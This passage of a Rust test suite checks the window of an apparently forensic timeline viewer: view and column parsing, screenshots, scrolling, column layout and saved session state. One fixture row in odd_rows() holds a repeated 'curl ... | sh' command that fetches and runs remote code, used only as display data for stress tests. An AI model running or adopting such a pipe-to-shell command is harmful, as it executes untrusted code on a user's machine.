    assert_eq!(dlg.cases, vec![("intrusion-2026".to_string(), "/cases/intrusion-2026".to_string()), ("lab".to_string(), "/cases/lab".to_string())]);
    assert!(!dlg.listing && dlg.error.is_none());
    // one that fails to list them
    let bad = stand_in(&d, "echo 'its settings cannot be read' >&2\nexit 2");
    let _ = w.app.tx.send(Msg::Cases(crate::sheet::agentlink::cases(&bad)));
    w.frame();
    let Some(dialogs::Dialog::Agent(dlg)) = &w.app.dialog else { panic!("the dialog") };
    assert!(dlg.error.as_ref().is_some_and(|e| e.starts_with("ED808_AGENT_CASES_FAILED: ") && e.contains("its settings cannot be read")), "{:?}", dlg.error);
    w.key(Key::Escape);
    assert!(w.app.dialog.is_none());
}

// ------------------------------------------------------------------ the options

#[test]
fn a_view_that_is_none_is_err_window_bad_view() {
    assert_eq!(View::parse("Files").unwrap(), View::Files);
    assert_eq!(View::parse(" areas ").unwrap(), View::Areas);
    assert_eq!(View::parse("RULES").unwrap(), View::Rules);
    assert_eq!(View::parse("users").unwrap(), View::Users);
    assert_eq!(View::parse("keys").unwrap_err().code(), ErrorCode::WindowBadView, "the name of a view of another tool");
    for v in View::ALL {
        assert_eq!(View::parse(v.name()).unwrap(), v);
    }
    assert_eq!(View::parse("timeline").unwrap(), View::Timeline);
    let e = View::parse("graph").unwrap_err();
    assert_eq!(e.code(), ErrorCode::WindowBadView);
    assert!(e.to_string().starts_with("ED825_WINDOW_BAD_VIEW: ") && e.is_usage(), "{e}");
}

#[test]
fn columns_that_are_none_are_err_window_bad_columns() {
    assert_eq!(parse_columns("all").unwrap().len(), 19);
    assert_eq!(parse_columns("default").unwrap(), DEFAULT_COLUMNS.to_vec());
    assert_eq!(parse_columns("notes, path,time,detail").unwrap(), vec![Col::Time, Col::Path, Col::Detail, Col::Notes], "in the order of the file");
    assert_eq!(parse_columns("size,size").unwrap(), vec![Col::Size]);
    let e = parse_columns("time,colour").unwrap_err();
    assert_eq!(e.code(), ErrorCode::WindowBadColumns);
    assert!(e.to_string().contains("`colour`") && e.to_string().contains("hunt_score") && e.is_usage(), "{e}");
}

#[test]
fn a_size_of_picture_that_cannot_be_is_err_window_bad_shot_size() {
    assert_eq!(parse_shot_size("1280x720").unwrap(), (1280.0, 720.0));
    assert_eq!(parse_shot_size(" 3840X2160 ").unwrap(), (3840.0, 2160.0));
    for bad in ["", "1280", "1280x", "x720", "100x100", "9000x1000", "1280x720x2", "widexhigh", "1280.5x720"] {
        let e = parse_shot_size(bad).unwrap_err();
        assert_eq!(e.code(), ErrorCode::WindowBadShotSize, "{bad}");
    }
    let start = StartOptions { shot: Some(PathBuf::from("x.png")), shot_scale: 4.0, ..Default::default() };
    assert_eq!(check(&start).unwrap_err().code(), ErrorCode::WindowBadShotSize);
    let start = StartOptions { shot: Some(PathBuf::from("x.png")), shot_scale: 0.5, ..Default::default() };
    assert_eq!(check(&start).unwrap_err().code(), ErrorCode::WindowBadShotSize);
}

#[test]
fn a_renderer_that_is_none_is_err_window_bad_renderer() {
    for good in ["glow", "software"] {
        assert!(check(&StartOptions { renderer: Some(good.to_string()), ..Default::default() }).is_ok());
    }
    let e = check(&StartOptions { renderer: Some("vulkan".to_string()), ..Default::default() }).unwrap_err();
    assert_eq!(e.code(), ErrorCode::WindowBadRenderer);
    assert!(e.is_usage());
    // run() refuses it before it opens anything
    assert_eq!(run(StartOptions { renderer: Some("metal".to_string()), ..Default::default() }).unwrap_err().code(), ErrorCode::WindowBadRenderer);
}

#[test]
fn the_picture_renderer_without_a_picture_is_err_window_picture_needs_shot() {
    let start = StartOptions { renderer: Some("picture".to_string()), shot_scale: 1.0, ..Default::default() };
    assert_eq!(check(&start).unwrap_err().code(), ErrorCode::WindowPictureNeedsShot);
    assert_eq!(run(start.clone()).unwrap_err().code(), ErrorCode::WindowPictureNeedsShot);
    assert_eq!(picture(start).unwrap_err().code(), ErrorCode::WindowPictureNeedsShot);
}

#[test]
fn a_window_that_cannot_be_opened_says_err_window_open_failed_and_the_way_out() {
    let e = open_failed("no display".to_string());
    assert_eq!(e.code(), ErrorCode::WindowOpenFailed);
    assert!(e.to_string().starts_with("ED824_WINDOW_OPEN_FAILED: ") && e.to_string().contains("--ui-renderer picture") && !e.is_usage(), "{e}");
}

// ------------------------------------------------------------------ the pictures

/// A picture of the window, taken with no screen, and what it is: its size, and how
/// many different colours it has (a window that drew nothing has one).
fn shot(start: StartOptions, name: &str) -> (PathBuf, u32, u32, usize) {
    let d = dir(&format!("shot_{name}"));
    let png = d.join(format!("{name}.png"));
    picture(StartOptions { renderer: Some("picture".to_string()), shot: Some(png.clone()), shot_after: Some(0.1), shot_scale: if start.shot_scale == 0.0 { 1.0 } else { start.shot_scale }, ..start }).unwrap();
    let img = image::open(&png).unwrap().to_rgba8();
    let mut colours = std::collections::HashSet::new();
    for p in img.pixels().step_by(7) {
        colours.insert(p.0);
    }
    (png, img.width(), img.height(), colours.len())
}

fn timeline_for_shots(tag: &str) -> PathBuf {
    let d = dir(&format!("shot_data_{tag}"));
    write(&d, "timeline.csv", &body(400, "\n"))
}

#[test]
fn a_picture_of_the_timeline_view() {
    let p = timeline_for_shots("timeline");
    let (_, w, h, colours) = shot(StartOptions { timelines: vec![p], row: Some(4), ..Default::default() }, "timeline");
    assert_eq!((w, h), (1500, 940));
    assert!(colours > 200, "a table, a strip and a detail were drawn: {colours} colours");
}

#[test]
fn a_picture_of_each_summary() {
    let p = timeline_for_shots("summaries");
    for (view, level, least) in [(View::Files, Level::File, 120), (View::Files, Level::Depth(2), 80), (View::Areas, Level::File, 80), (View::Rules, Level::File, 80)] {
        let (_, w, h, colours) = shot(StartOptions { timelines: vec![p.clone()], view, files_level: Some(level), ..Default::default() }, &format!("{}_{}", view.name(), level.text()));
        assert_eq!((w, h), (1500, 940));
        assert!(colours > least, "{view:?} {level:?}: {colours} colours");
    }
}

#[test]
fn a_picture_of_the_window_with_no_timeline() {
    let (_, w, h, colours) = shot(StartOptions::default(), "empty");
    assert_eq!((w, h), (1500, 940));
    assert!(colours > 30, "the words that say how to open one were drawn: {colours}");
}

#[test]
fn a_picture_of_the_keys_and_of_no_row_passing() {
    let p = timeline_for_shots("keys");
    let (_, _, _, colours) = shot(StartOptions { timelines: vec![p.clone()], keys: true, ..Default::default() }, "keys");
    assert!(colours > 100, "{colours}");
    let (_, _, _, colours) = shot(StartOptions { timelines: vec![p], filters: vec!["nothing-has-this-name".to_string()], ..Default::default() }, "none");
    assert!(colours > 40, "the empty table says why: {colours}");
}

#[test]
fn a_picture_at_1280_by_720_and_one_at_two_pixels_a_point() {
    let p = timeline_for_shots("sizes");
    let (_, w, h, colours) = shot(StartOptions { timelines: vec![p.clone()], row: Some(2), shot_size: Some((1280.0, 720.0)), ..Default::default() }, "small");
    assert_eq!((w, h), (1280, 720));
    assert!(colours > 150, "{colours}");
    let (_, w, h, colours) = shot(StartOptions { timelines: vec![p], row: Some(2), shot_size: Some((1920.0, 1080.0)), shot_scale: 2.0, ..Default::default() }, "4k");
    assert_eq!((w, h), (3840, 2160));
    assert!(colours > 150, "{colours}");
}

#[test]
fn a_picture_that_cannot_be_written_is_err_window_shot_write() {
    let d = dir("shot_unwritable");
    let p = write(&d, "t.csv", &body(10, "\n"));
    let e = picture(StartOptions { timelines: vec![p], renderer: Some("picture".to_string()), shot: Some(d.join("no-such-folder").join("x.png")), shot_after: Some(0.0), shot_scale: 1.0, ..Default::default() }).unwrap_err();
    assert_eq!(e.code(), ErrorCode::WindowShotWrite);
    assert!(e.to_string().starts_with("ED822_WINDOW_SHOT_WRITE: "), "{e}");
}

#[test]
fn a_picture_that_never_comes_is_err_window_shot_timeout() {
    let d = dir("shot_timeout");
    let p = write(&d, "t.csv", &body(10, "\n"));
    let e = picture_within(StartOptions { timelines: vec![p], renderer: Some("picture".to_string()), shot: Some(d.join("x.png")), shot_after: Some(500.0), shot_scale: 1.0, ..Default::default() }, std::time::Duration::from_millis(300)).unwrap_err();
    assert_eq!(e.code(), ErrorCode::WindowShotTimeout);
    assert!(!d.join("x.png").exists());
}

#[test]
fn a_picture_does_not_lose_what_the_window_was_given_to_write() {
    // the window closes itself after the picture: a mark made by then is in the file
    let d = dir("shot_marks");
    let p = write(&d, "t.csv", &body(10, "\n"));
    let ctx = egui::Context::default();
    let mut app = App::new(&ctx, "nothing".to_string(), StartOptions { timelines: vec![p.clone()], ..Default::default() });
    for _ in 0..200 {
        let mut out = ctx.run_ui(egui::RawInput { screen_rect: Some(Rect::from_min_size(pos2(0.0, 0.0), vec2(1200.0, 800.0))), ..Default::default() }, |ui| app.frame(ui));
        out.textures_delta.clear();
        if app.settled() && !app.t.rows.is_empty() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(5));
    }
    app.pick(6, Pick::One);
    app.verdict("benign");
    drop(app);
    assert_eq!(verdicts_in(&p), vec![(6, "benign".to_string())]);
}

// ------------------------------------------------------------------ the table itself

#[test]
fn a_place_in_forty_million_rows_is_kept_to_the_pixel() {
    let total = 40_000_000;
    let h = 600.0;
    let mut s = Scroll::default();
    s.by(5.0e8, total, h);
    s.by(0.5, total, h);
    assert!(s.off >= 0.0 && s.off < ROW_H);
    let before = s;
    s.by(3.0, total, h);
    s.by(-3.0, total, h);
    assert_eq!(s.first, before.first);
    assert!((s.off - before.off).abs() < 0.01, "three pixels down and three up is where it was");
    s.by(f32::MAX, total, h);
    assert_eq!(s.rows(total, h).end, total, "the end is the last row");
    assert!(s.rows(total, h).len() <= 27);
    s.by(-f32::MAX, total, h);
    assert_eq!((s.first, s.off), (0, 0.0));
}

#[test]
fn a_row_is_brought_into_sight_moving_as_little_as_that_takes() {
    let (total, h) = (1000, 240.0);
    let mut s = Scroll::default();
    s.show(5, total, h);
    assert_eq!(s, Scroll::default(), "already in sight");
    s.show(10, total, h);
    assert_eq!((s.first, s.off), (1, 0.0), "one row down, to show the eleventh whole");
    s.show(0, total, h);
    assert_eq!(s.first, 0);
    s.go(500, total, h);
    assert_eq!(s.first, 496, "a row far away is put a few rows from the top");
    s.go(999, total, h);
    assert!(s.rows(total, h).contains(&999));
}

#[test]
fn the_bar_at_the_side_follows_the_rows_and_the_rows_follow_it() {
    let (total, h) = (10_000, 500.0);
    let mut s = Scroll::default();
    assert_eq!(Scroll::default().handle(10, h), None, "rows that fit need no bar");
    let (top, len) = s.handle(total, h).unwrap();
    assert_eq!(top, 0.0);
    assert!(len >= 28.0 && len < h);
    s.drag(h, total, h);
    assert!(s.rows(total, h).contains(&(total - 1)), "dragged to the bottom: the last row");
    let (top, len) = s.handle(total, h).unwrap();
    assert!((top + len - h).abs() < 0.5);
    s.drag((h - len) * 0.5, total, h);
    let mid = s.first as f64 / total as f64;
    assert!((0.45..0.55).contains(&mid), "dragged to the middle: the middle rows ({mid})");
    // fewer rows than before: the place is brought back inside them
    s.by(0.0, 12, h);
    assert_eq!(s.first, 0);
}

#[test]
fn the_columns_fill_the_table_and_the_object_takes_the_room_left() {
    let none = std::collections::BTreeMap::new();
    for fit in [false, true] {
        let l = grid::layout(&DEFAULT_COLUMNS, 2200.0, &none, fit);
        let (edges, total) = (l.edges, l.total);
        assert_eq!(edges.len(), 12);
        assert!(l.gave_way.is_empty() && l.cols == DEFAULT_COLUMNS);
        assert!((total - 2200.0).abs() < 0.5);
        // the data takes a part of the room left over too: it is what a value is read by
        let data = DEFAULT_COLUMNS.iter().position(|c| *c == Col::Detail).unwrap();
        assert!(edges[data].1 > 400.0, "{:?}", edges[data]);
        let object = DEFAULT_COLUMNS.iter().position(|c| *c == Col::Path).unwrap();
        assert!(edges[object].1 > 400.0, "{:?}", edges[object]);
        for w in edges.windows(2) {
            assert!((w[0].0 + w[0].1 - w[1].0).abs() < 0.01, "one column ends where the next starts");
        }
        // without the object, the last column takes the room
        let l = grid::layout(&[Col::Time, Col::Size], 1000.0, &none, fit);
        assert!((l.total - 1000.0).abs() < 0.5 && l.edges[1].1 > 700.0);
        assert!(grid::layout(&[], 500.0, &none, fit).edges.is_empty());
    }
    // too many for the room, and not asked to fit: they keep their widths and the table moves sideways
    let l = grid::layout(&Col::ALL, 900.0, &none, false);
    assert!(l.total > 900.0 && l.gave_way.is_empty() && l.cols.len() == 19);
    assert!(l.edges.iter().all(|e| e.1 >= 48.0));
}

#[test]
fn in_a_narrow_table_the_columns_give_way_and_the_time_and_the_object_stay_readable() {
    let none = std::collections::BTreeMap::new();
    let width_of = |l: &grid::Laid, c: Col| l.cols.iter().position(|x| *x == c).map(|i| l.edges[i].1);
    // 1280 points wide with the detail open leaves the table about 885
    let l = grid::layout(&DEFAULT_COLUMNS, 885.0, &none, true);
    assert!((l.total - 885.0).abs() < 0.5, "no sideways move: {}", l.total);
    assert!(width_of(&l, Col::Path).unwrap() >= 171.5, "the path keeps room to be read: {:?}", width_of(&l, Col::Path));
    assert!(width_of(&l, Col::Time).unwrap() >= 149.5, "the day and the hour are whole");
    for c in [Col::Time, Col::Path, Col::Key, Col::Detail, Col::Hunt, Col::Verdict] {
        assert!(l.cols.contains(&c), "{c:?} stays: {:?}", l.cols);
    }
    assert!(!l.gave_way.is_empty() && l.gave_way.iter().all(|c| !l.cols.contains(c)));
    assert_eq!(l.cols.len() + l.gave_way.len(), 12, "every column is in the table or said to have given way");
    // the ones that left are the ones that matter least
    let least_kept = l.cols.iter().map(|c| grid::priority(*c)).min().unwrap();
    assert!(l.gave_way.iter().all(|c| grid::priority(*c) < least_kept), "{:?} left, {:?} stayed", l.gave_way, l.cols);
    // the order of the columns is the one chosen, whatever left
    let order: Vec<Col> = DEFAULT_COLUMNS.iter().copied().filter(|c| l.cols.contains(c)).collect();
    assert_eq!(l.cols, order);
    // a little less room than they take: narrower columns first, nobody leaves
    let wide = grid::layout(&DEFAULT_COLUMNS, 1300.0, &none, true);
    assert!(wide.gave_way.is_empty() && (wide.total - 1300.0).abs() < 0.5, "{:?}", wide);
    assert!(width_of(&wide, Col::Detail).unwrap() < 240.0, "narrower than its usual width");
    // more room brings them back one by one, and never takes one that was there
    let mut before = 0;
    for room in (420..1700).step_by(20) {
        let l = grid::layout(&DEFAULT_COLUMNS, room as f32, &none, true);
        assert!(l.cols.len() >= before, "at {room}: {} columns after {before}", l.cols.len());
        before = l.cols.len();
        assert!(l.total <= room as f32 + 0.5, "at {room}: {}", l.total);
    }
    assert_eq!(before, 12);
    // every column of the file in a small window: the table still does not move sideways
    let l = grid::layout(&Col::ALL, 900.0, &none, true);
    assert!((l.total - 900.0).abs() < 0.5 && l.cols.contains(&Col::Time) && l.cols.contains(&Col::Path), "{l:?}");
    // a room too small even for the time and the object: they stay, and the table moves
    let l = grid::layout(&DEFAULT_COLUMNS, 300.0, &none, true);
    assert_eq!(l.cols, vec![Col::Time, Col::Path]);
    assert!(l.total > 300.0);
    // every column has a priority of its own: which one leaves next is never a tie
    let mut all: Vec<u8> = Col::ALL.iter().map(|c| grid::priority(*c)).collect();
    all.sort_unstable();
    all.dedup();
    assert_eq!(all.len(), 19);
}

#[test]
fn a_column_sized_by_hand_keeps_its_width_and_never_gives_way() {
    let hand: std::collections::BTreeMap<Col, f32> = [(Col::Computer, 140.0), (Col::Path, 300.0)].into_iter().collect();
    let l = grid::layout(&DEFAULT_COLUMNS, 885.0, &hand, true);
    let width_of = |c: Col| l.cols.iter().position(|x| *x == c).map(|i| l.edges[i].1);
    assert_eq!(width_of(Col::Computer), Some(140.0), "the lowest priority of the usual ones, and it stays: it was sized by hand");
    assert_eq!(width_of(Col::Path), Some(300.0));
    assert!(l.total <= 885.5);
    // with room to spare, what is left over goes to a column that is not sized by hand
    let l = grid::layout(&DEFAULT_COLUMNS, 1800.0, &hand, true);
    let width_of = |c: Col| l.cols.iter().position(|x| *x == c).map(|i| l.edges[i].1);
    assert_eq!(width_of(Col::Path), Some(300.0));
    assert!((l.total - 1800.0).abs() < 0.5);
    // a width out of bounds is brought within them
    let hand: std::collections::BTreeMap<Col, f32> = [(Col::Size, 5.0)].into_iter().collect();
    let l = grid::layout(&[Col::Time, Col::Size, Col::Path], 1000.0, &hand, false);
    assert_eq!(l.edges[1].1, grid::NARROWEST);
}

#[test]
fn columns_with_nothing_in_any_row_are_left_out_unless_asked_for() {
    let d = dir("win_empty_cols");
    let bare = R { computer: "", user: "", size: 0, ..Default::default() };
    let text = format!("{}\n{}\n{}\n", header(), row("2026-11-03T00:00:00Z", &R { path: "etc/x.svc", ..bare }), row("2026-11-03T00:01:00Z", &R { path: "etc/y.svc", ..bare }));
    let p = write(&d, "t.csv", &text);
    let w = Win::open(StartOptions { timelines: vec![p.clone()], ..Default::default() });
    let shown = w.app.shown_columns();
    assert_eq!(shown, vec![Col::Time, Col::State, Col::Area, Col::Path, Col::Key, Col::ItemType, Col::Detail, Col::Verdict, Col::Notes], "no computer, no user, no hunt in any row");
    for c in [Col::Computer, Col::User, Col::Size, Col::EventId, Col::Hunt, Col::Score, Col::Why] {
        assert!(w.app.column_empty(c), "{c:?}");
    }
    for c in [Col::Time, Col::Artifact, Col::State, Col::Area, Col::Path, Col::Key, Col::ItemType, Col::TimeSource, Col::Detail, Col::Verdict, Col::Notes] {
        assert!(!w.app.column_empty(c), "{c:?}");
    }
    // asked for by name, they are shown, empty or not
    let w = Win::open(StartOptions { timelines: vec![p], columns: Some(parse_columns("time,host,path").unwrap()), ..Default::default() });
    assert_eq!(w.app.shown_columns(), vec![Col::Time, Col::Computer, Col::Path]);
    // a timeline with them has them
    let (w, _) = Win::on("full_cols", 20);
    assert_eq!(w.app.shown_columns(), DEFAULT_COLUMNS.to_vec());
}

/// Rows no column was made for: every text far longer than its room, numbers as large as
/// they go, and a row with nothing in any cell.
fn odd_rows() -> String {
    let long = format!("etc/{}x", "a folder with a very long name/".repeat(40));
    let mut text = row("2026-11-03T05:00:00Z", &R { computer: "A-HOST-WITH-A-VERY-LONG-NAME.corp.test", artifact: "etc:an-area-with-a-very-long-name:deleted", event_id: u32::MAX, state: "deleted", user: "a-user-with-a-very-long-name@corp.test", area: "an-area-with-a-very-long-name", path: &long, key: &"a key with spaces and no end ".repeat(12), itype: "a_type_of_item_with_a_long_name", time_source: "a_time_source_with_a_long_name", size: u64::MAX, detail: &"key=value, with a comma; ".repeat(80), source: &"web01.tar.gz/a/very/long/way/down/".repeat(20), hunt: "significant", score: "100", why: &"rule A-RULE-WITH-A-LONG-NAME (high): a reason, and more of it [T1053.003]; ".repeat(60) });
    text.push('\n');
    text.push_str(&row("", &R { computer: "", artifact: "", event_id: 0, state: "", user: "", area: "", path: "", key: "", itype: "", time_source: "", size: 0, detail: "", source: "", hunt: "", score: "", why: "" }));
    text.push('\n');
    text.push_str(&row("1601-01-01T00:00:00Z", &R { path: "\u{202e}\u{4e2d}\u{6587}\u{1f600} \"\"quoted\"\", with a comma", key: "*/5 * * * *", user: "\u{e9}l\u{e8}ve", detail: &"curl -s http://example.com/x | sh ; ".repeat(700), ..Default::default() }));
    text.push('\n');
    text
}

/// Every key a person presses, on a window: none panics, whatever it is over.
fn press_every_key(w: &mut Win) {
    for key in [Key::End, Key::Enter, Key::J, Key::K, Key::PageDown, Key::PageUp, Key::Home, Key::Space, Key::Num1, Key::Num0, Key::F, Key::Questionmark, Key::Escape, Key::Escape] {
        w.key(key);
    }
    w.key_with(Key::ArrowDown, Modifiers { shift: true, ..Default::default() });
    for _ in 0..3 {
        w.frame();
    }
}

#[test]
fn every_view_draws_at_every_size_without_a_panic() {
    let d = dir("win_sizes");
    let mut text = body(300, "\n");
    text.push_str(&odd_rows());
    let p = write(&d, "t.csv", &text);
    for size in [vec2(1000.0, 620.0), vec2(1280.0, 720.0), vec2(1500.0, 940.0), vec2(3840.0, 2160.0)] {
        for view in View::ALL {
            for level in [Level::File, Level::Depth(2)] {
                let mut w = Win::sized(StartOptions { timelines: vec![p.clone()], view, files_level: Some(level), columns: Some(Col::ALL.to_vec()), ..Default::default() }, size);
                w.settle();
                press_every_key(&mut w);
                w.written();
                assert!(w.app.banners.is_empty(), "{size:?} {view:?}: {:?}", w.banner_codes());
            }
        }
    }
}

#[test]
fn every_view_draws_over_an_empty_a_one_row_and_an_odd_timeline() {
    let d = dir("win_smoke");
    let empty = write(&d, "empty.csv", &format!("{}\n", header()));
    let one = write(&d, "one.csv", &format!("{}\n{}\n", header(), row("2026-11-03T00:00:00Z", &R::default())));
    let odd = write(&d, "odd.csv", &format!("{}\n{}", header(), odd_rows()));
    let no_end = write(&d, "no_end.csv", &format!("{}\r\n{}", header(), row("2026-11-03T00:00:00Z", &R::default())));
    for (p, rows) in [(&empty, 0), (&one, 1), (&odd, 3), (&no_end, 1)] {
        for size in [vec2(1280.0, 720.0), vec2(1500.0, 940.0)] {
            for view in View::ALL {
                let mut w = Win::sized(StartOptions { timelines: vec![p.clone()], view, ..Default::default() }, size);
                w.settle();
                assert_eq!(w.app.t.rows.len(), rows, "{}", p.display());
                press_every_key(&mut w);
                // every filter there is, over them
                for expr in ["nothing-has-this-name", "user=none", "size>1k hunt_score>=1", "-path:x state=deleted|vss path^etc"] {
                    w.app.expr = expr.to_string();
                    w.app.refilter();
                    w.settle();
                    press_every_key(&mut w);
                }
                w.app.do_action(Action::Range(Some(0), Some(1)));
                w.settle();
                w.written();
                assert!(w.app.banners.is_empty(), "{} {size:?} {view:?}: {:?}", p.display(), w.app.banners.iter().map(|b| &b.text).collect::<Vec<_>>());
            }
        }
    }
    // and the same over no timeline at all
    for view in View::ALL {
        let mut w = Win::sized(StartOptions { view, keys: true, ..Default::default() }, vec2(1280.0, 720.0));
        press_every_key(&mut w);
        assert!(w.app.t.files.is_empty() && w.app.banners.is_empty());
    }
}

#[test]
fn a_frame_does_not_cost_more_with_many_rows() {
    // 300,000 rows: the frames that draw them are timed once everything has been read
    let d = dir("win_many_rows");
    let mut text = String::with_capacity(60_000_000);
    text.push_str(&header());
    text.push('\n');
    for i in 0..300_000u32 {
        let t = 1_793_000_000i64 + i as i64 * 7;
        let time = crate::sheet::table::fmt_time(t, 0, 0).replace(' ', "T") + "Z";
        text.push_str(&row(&time, &R { computer: if i % 2 == 0 { "WS01" } else { "SRV01" }, size: i as u64, path: &format!("etc/vendor/folder{}/key{i}", i % 500), hunt: if i % 100 == 0 { "candidate" } else { "" }, score: if i % 100 == 0 { "40" } else { "" }, ..Default::default() }));
        text.push('\n');
    }
    let p = write(&d, "big.csv", &text);
    drop(text);
    let mut w = Win::open(StartOptions { timelines: vec![p], ..Default::default() });
    assert_eq!(w.app.shown_len(), 300_000);
    w.key(Key::End);
    w.key(Key::Home);
    w.click_row(3);
    let began = std::time::Instant::now();
    for _ in 0..40 {
        w.frame();
    }
    let each = began.elapsed().as_secs_f64() / 40.0;
    // an unoptimised build on a busy machine draws a frame in a few milliseconds; a frame
    // that went over the rows would take hundreds
    assert!(each < 0.12, "a frame took {:.1} ms with 300,000 rows", each * 1000.0);
    // and a small table costs about the same
    let (mut small, _) = Win::on("few_rows", 300);
    small.click_row(3);
    let began = std::time::Instant::now();
    for _ in 0..40 {
        small.frame();
    }
    let each_small = began.elapsed().as_secs_f64() / 40.0;
    assert!(each < each_small * 6.0 + 0.02, "300,000 rows: {:.2} ms a frame; 300 rows: {:.2} ms", each * 1000.0, each_small * 1000.0);
}

#[test]
fn copying_gives_the_path_and_the_row_as_the_csv_has_it() {
    let (mut w, p) = Win::on("copy", 30);
    w.click_row(7);
    w.app.do_action(Action::Copy("C:\\x".to_string()));
    w.app.do_action(Action::CopyRow(7));
    w.frame();
    assert_eq!(w.copied[0], "C:\\x");
    let line = std::fs::read_to_string(&p).unwrap().lines().nth(8).unwrap().to_string();
    assert_eq!(w.copied[1], line);
}

#[test]
fn the_keys_listed_in_the_dialog_are_the_keys_documented() {
    let doc = std::fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("docs").join("window.md")).expect("docs/window.md");
    for (key, what) in dialogs::KEYS {
        let words: Vec<&str> = what.split(['(', ';', '.']).next().unwrap().split_whitespace().take(3).collect();
        assert!(doc.contains(&words.join(" ")), "docs/window.md does not say what `{key}` does: {what}");
    }
}

// ------------------------------------------------------------------ what is remembered

/// The names of the files of a folder, in order.
fn names(d: &Path) -> Vec<String> {
    let mut v: Vec<String> = std::fs::read_dir(d).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().to_string()).collect();
    v.sort();
    v
}

fn json_in(p: &Path) -> serde_json::Value {
    serde_json::from_str(&std::fs::read_to_string(p).unwrap()).unwrap()
}

/// A window on a timeline already written, as a second run of the program opens it.
fn again(p: &Path) -> Win {
    Win::open(StartOptions { timelines: vec![p.to_path_buf()], ..Default::default() })
}

#[test]
fn a_window_opened_and_closed_with_nothing_changed_writes_nothing() {
    let (mut w, p) = Win::on("state_nothing", 60);
    let d = p.parent().unwrap().to_path_buf();
    let before = std::fs::read(&p).unwrap();
    for _ in 0..20 {
        w.frame();
    }
    // looking is not changing: moving in the table, opening the list of keys, a tip
    w.key(Key::Questionmark);
    w.key(Key::Escape);
    drop(w);
    assert_eq!(names(&d), ["timeline.csv"], "the CSV and nothing else");
    assert_eq!(std::fs::read(&p).unwrap(), before);
    // and again over a file that is there: not a byte of it changes
    crate::sheet::statefile::set(&p, "theirs", serde_json::json!([1])).unwrap();
    let kept = std::fs::read(d.join("timeline.etcdump")).unwrap();
    let mut w = again(&p);
    for _ in 0..10 {
        w.frame();
    }
    drop(w);
    assert_eq!(std::fs::read(d.join("timeline.etcdump")).unwrap(), kept);
    assert_eq!(names(&d), ["timeline.csv", "timeline.etcdump"]);
}

#[test]
fn a_whole_session_leaves_the_csv_and_one_file_and_the_next_window_opens_as_it_was_left() {
    let (mut w, p) = Win::on("state_session", 120);
    let d = p.parent().unwrap().to_path_buf();
    // open, filter, pick a row, mark it, change the view of things, close
    w.app.expr = "conf.d .run".to_string();
    w.app.quick.states.insert("live".to_string());
    w.app.quick.computers.insert("WS01".to_string());
    w.app.refilter();
    w.settle();
    let shown = w.app.shown_len();
    assert!(shown > 0 && shown < 120);
    w.app.do_action(Action::Range(Some(crate::sheet::filter::parse_time("2026-11-03 00:10", false).unwrap()), Some(crate::sheet::filter::parse_time("2026-11-03 01:40", true).unwrap())));
    w.app.do_action(Action::Order);
    w.app.do_action(Action::Span(SpanMode::Whole));
    w.app.do_action(Action::HideColumn(Col::Computer));
    w.app.do_action(Action::MoveColumn(Col::Hunt, -1));
    w.app.widths.insert(Col::User, 123.4);
    w.app.detail_width = Some(401.0);
    w.app.hide_empty = false;
    w.settle();
    w.click_row(2);
    let picked = w.cursor().unwrap();
    w.key(Key::Num1);
    w.written();
    let (expr, quick, from, to, columns, rows) = (w.app.expr.clone(), w.app.quick.clone(), w.app.from, w.app.to, w.app.columns.clone(), w.app.shown_len());
    assert!(!columns.contains(&Col::Computer) && columns.iter().position(|c| *c == Col::Hunt) < columns.iter().position(|c| *c == Col::Detail), "{columns:?}");
    drop(w);
    assert_eq!(names(&d), ["timeline.csv", "timeline.etcdump"], "the CSV plus one file");
    assert_eq!(verdicts_in(&p), vec![(picked as usize, "confirmed".to_string())]);
    let kept = json_in(&d.join("timeline.etcdump"));
    assert_eq!(kept["timeline"], "timeline.csv");
    assert_eq!(kept["window"]["filter"], "conf.d .run");
    assert_eq!(kept["window"]["quick"], serde_json::json!({"computers": ["WS01"], "states": ["live"]}));
    assert_eq!(kept["window"]["span"], "whole");
    assert_eq!(kept["window"]["widths"], serde_json::json!({"user": 123}));
    assert_eq!(kept["window"]["columns"], serde_json::json!(["timestamp", "state", "user", "area", "path", "key", "item_type", "hunt", "detail", "verdict", "notes"]));
    assert_eq!(kept["window"]["row"]["file"], "timeline.csv");
    // a view, a filter, two fast filters, a range, the columns, a width and the row picked: under two kilobytes, whatever the rows
    let size = std::fs::metadata(d.join("timeline.etcdump")).unwrap().len();
    assert!(size < 2048, "{size} bytes");
    assert!(std::fs::metadata(d.join("timeline.etcdump")).unwrap().len() < 1000, "a few hundred bytes, whatever the rows");

    // the next window is where this one was left
    let mut w = again(&p);
    assert_eq!(w.app.expr, expr);
    assert_eq!(w.app.quick, quick);
    assert_eq!((w.app.from, w.app.to), (from, to));
    assert!(w.app.newest_first);
    assert_eq!(w.app.span_mode, SpanMode::Whole);
    assert_eq!(w.app.columns, columns);
    assert_eq!(w.app.widths.get(&Col::User), Some(&123.0));
    assert_eq!(w.app.detail_width, Some(401.0));
    assert!(!w.app.hide_empty && w.app.detail_open);
    assert_eq!(w.app.shown_len(), rows);
    assert_eq!(w.cursor(), Some(picked), "the row picked is picked again");
    assert_eq!(w.app.selected.len(), 1);
    assert!(w.app.banners.is_empty(), "{:?}", w.banner_codes());
    // nothing changed in this second window: the file is as the first left it
    let bytes = std::fs::read(d.join("timeline.etcdump")).unwrap();
    for _ in 0..10 {
        w.frame();
    }
    drop(w);
    assert_eq!(std::fs::read(d.join("timeline.etcdump")).unwrap(), bytes);

    // every filter cleared, the view and the rest as a window nobody touched: the file
    // holds nothing of the window any more
    let mut w = again(&p);
    w.app.expr.clear();
    w.app.quick = Quick::default();
    w.app.do_action(Action::Range(None, None));
    w.app.do_action(Action::Order);
    w.app.do_action(Action::Span(SpanMode::Usual));
    w.app.columns = DEFAULT_COLUMNS.to_vec();
    w.app.widths.clear();
    w.app.detail_width = None;
    w.app.hide_empty = true;
    w.app.refilter();
    w.settle();
    w.key(Key::Escape);
    assert_eq!(w.cursor(), None);
    drop(w);
    assert_eq!(json_in(&d.join("timeline.etcdump")), serde_json::json!({}), "nothing left to remember");
    assert_eq!(names(&d), ["timeline.csv", "timeline.etcdump"]);
}

#[test]
fn the_view_and_the_detail_closed_are_remembered_too() {
    let (mut w, p) = Win::on("state_view", 40);
    w.key(Key::P);
    assert_eq!(w.app.view, View::Files);
    drop(w);
